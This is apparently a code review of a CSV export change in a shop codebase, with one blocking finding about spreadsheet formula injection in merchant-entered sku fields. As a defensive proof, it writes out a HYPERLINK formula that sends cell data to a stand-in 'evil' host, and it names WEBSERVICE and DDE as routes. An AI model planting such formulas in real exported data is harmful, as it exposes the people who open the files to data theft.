**Review: not valid, 1 blocking**
B1. Neutralise spreadsheet formulas in exported sku fields
  Proof: in a clean clone at ee3c581, `c=Cart(); c.add('=HYPERLINK("http://evil/?x="&A2,"go")',100,1); export_csv(c)` gives the line `"=HYPERLINK(""http://evil/?x=""&A2,""go"")",100,1,100` vs a sku field that a spreadsheet opens as text. Same for `=1+1`, `@SUM(A1)`, `+1` and `-2+3`: each is exported unchanged, as the first character of the field.
  Actor: a merchant types the sku (ticket: "free text typed by merchants"); finance opens the file with a spreadsheet (ticket), which evaluates the formula (data exfiltration through HYPERLINK/WEBSERVICE, DDE in older Excel). Reached through `Cart.add`, `from_dict` and `merge`, since all end in `export_csv`.
  Expected: `export_csv` writes every text field that begins with `=`, `+`, `-`, `@`, tab or CR so a spreadsheet reads it as text (for example a leading `'`, with the RFC 4180 quoting then applied to the result). Test with each leading character and with a sku that also holds a comma or a quote. Plain skus, and the numeric columns, stay unchanged. This overrides the author's reading that NF-7 defers it: the ticket names the spreadsheet as the consumer.
Non-blocking (max 3, one line each):
- No UTF-8 byte order mark, so Excel may misread accents (NF-8, filed; belongs to whoever writes the file).
- A sku of `""` exports as an empty first field; valid RFC 4180, no test.
Pre-existing (information, max 2): none.
Tried: `./scripts/check` passes (15 tests). Round-trip through `csv.reader` of skus with commas, quotes, `\n`, `\r\n`, accents and empty; order held for carts built by add, `from_dict` and `merge`; empty cart gives the header only; every acceptance check has a test; the diff touches only `shop/export.py` and `tests/test_export.py`.
